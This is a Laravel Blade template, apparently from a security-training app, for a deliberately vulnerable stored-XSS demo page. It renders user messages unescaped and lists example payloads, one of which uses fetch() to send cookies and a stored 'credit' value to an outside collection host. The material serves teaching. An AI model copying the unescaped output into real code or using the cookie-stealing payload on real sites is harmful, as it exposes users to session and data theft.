<x-app-layout>
    <x-slot name="header">
        <h2 class="font-semibold text-xl text-gray-800 leading-tight">
            {{ __('Stored XSS Demo') }}
        </h2>
    </x-slot>

    <div class="py-12">
        <div class="max-w-7xl mx-auto sm:px-6 lg:px-8">
            <div class="bg-white overflow-hidden shadow-sm sm:rounded-lg">
                <div class="p-6 text-gray-900">
                    <div class="xss-demo-container">
                        <div class="text-center mb-8">
                            <h3 class="text-2xl font-bold mb-2">Stored Cross-Site Scripting (XSS) Demo</h3>
                            <p class="text-gray-600">This page demonstrates how stored XSS vulnerabilities can be exploited</p>
                        </div>

                        <div class="bg-red-100 border-l-4 border-red-500 p-4 mb-6">
                            <div class="flex">
                                <div class="flex-shrink-0">
                                    <svg class="h-5 w-5 text-red-500" xmlns="http://www.w3.org/2000/svg" viewBox="0 0 20 20" fill="currentColor">
                                        <path fill-rule="evenodd" d="M10 18a8 8 0 100-16 8 8 0 000 16zM8.707 7.293a1 1 0 00-1.414 1.414L8.586 10l-1.293 1.293a1 1 0 101.414 1.414L10 11.414l1.293 1.293a1 1 0 001.414-1.414L11.414 10l1.293-1.293a1 1 0 00-1.414-1.414L10 8.586 8.707 7.293z" clip-rule="evenodd" />
                                    </svg>
                                </div>
                                <div class="ml-3">
                                    <p class="text-sm text-red-700">
                                        <strong>WARNING:</strong> This page contains intentionally vulnerable code for educational purposes only.
                                        Never use this approach in production code.
                                    </p>
                                </div>
                            </div>
                        </div>

                        <div class="grid grid-cols-1 lg:grid-cols-2 gap-8">
                            <div>
                                <h4 class="text-xl font-bold mb-4">Post a Message</h4>
                                <form method="GET" action="{{ route('security.xss') }}" class="mb-6">
                                    <div class="mb-4">
                                        <label class="block text-gray-700 text-sm font-bold mb-2" for="message">
                                            Message
                                        </label>
                                        <textarea name="message" class="shadow appearance-none border rounded w-full py-2 px-3 text-gray-700 leading-tight focus:outline-none focus:shadow-outline" 
                                                  id="message" rows="4" placeholder='Try: <script>alert("XSS Attack!")</script>'>{{ $message ?? '' }}</textarea>
                                        <p class="text-gray-500 text-xs mt-1">Try entering: <code class="bg-gray-200 px-1">&lt;script&gt;alert("XSS Attack!")&lt;/script&gt;</code></p>
                                    </div>
                                    
                                    <div class="flex items-center justify-between">
                                        <button class="bg-red-500 hover:bg-red-700 text-white font-bold py-2 px-4 rounded focus:outline-none focus:shadow-outline" type="submit">
                                            Post Message
                                        </button>
                                    </div>
                                </form>

                                <div class="bg-gray-50 p-4 rounded">
                                    <h5 class="font-bold mb-2">Vulnerable Code Example:</h5>
                                    <pre class="bg-black text-green-400 p-3 rounded text-sm overflow-x-auto"><code>// VULNERABLE CODE - Storing raw user input
$savedMessages[] = [
    'content' => $message,  // No sanitization!
    'timestamp' => now()->format('Y-m-d H:i:s')
];</code></pre>
                                </div>
                            </div>

                            <div>
                                <h4 class="text-xl font-bold mb-4">Posted Messages</h4>
                                
                                @if(count($savedMessages) > 0)
                                    <div class="space-y-4">
                                        @foreach(array_reverse($savedMessages) as $msg)
                                            <div class="bg-white border border-gray-200 rounded p-4">
                                                <div class="text-sm text-gray-500 mb-2">{{ $msg['timestamp'] }}</div>
                                                <div class="message-content">
                                                    {!! $msg['content'] !!} <!-- VULNERABLE: Not escaping output -->
                                                </div>
                                            </div>
                                        @endforeach
                                    </div>
                                @else
                                    <div class="bg-gray-100 border border-gray-400 text-gray-700 px-4 py-3 rounded">
                                        No messages posted yet. Post a message to see it displayed here.
                                    </div>
                                @endif
                            </div>
                        </div>

                        <div class="mt-8 bg-yellow-50 border-l-4 border-yellow-400 p-4">
                            <div class="flex">
                                <div class="flex-shrink-0">
                                    <svg class="h-5 w-5 text-yellow-400" xmlns="http://www.w3.org/2000/svg" viewBox="0 0 20 20" fill="currentColor">
                                        <path fill-rule="evenodd" d="M18 10a8 8 0 11-16 0 8 8 0 0116 0zm-7-4a1 1 0 11-2 0 1 1 0 012 0zM9 9a1 1 0 000 2v3a1 1 0 001 1h1a1 1 0 100-2v-3a1 1 0 00-1-1H9z" clip-rule="evenodd" />
                                    </svg>
                                </div>
                                <div class="ml-3">
                                    <h3 class="text-sm font-medium text-yellow-800">How to Exploit This Vulnerability</h3>
                                    <div class="mt-2 text-sm text-yellow-700">
                                        <ul class="list-disc pl-5 space-y-1">
                                            <li>Enter <code class="bg-gray-200 px-1">&lt;script&gt;alert("XSS Attack!")&lt;/script&gt;</code> to execute JavaScript</li>
                                            <li>Enter <code class="bg-gray-200 px-1">&lt;img src="x" onerror="alert('XSS')"&gt;</code> to trigger an error event</li>
                                            <li>Enter <code class="bg-gray-200 px-1">&lt;script&gt;fetch('http://websecservice.localhost.com/collect?name='+document.cookie+'&credit='+localStorage.getItem('credit'))&lt;/script&gt;</code> to steal user data</li>
                                        </ul>
                                    </div>
                                </div>
                            </div>
                        </div>
                    </div>
                </div>
            </div>
        </div>
    </div>
</x-app-layout>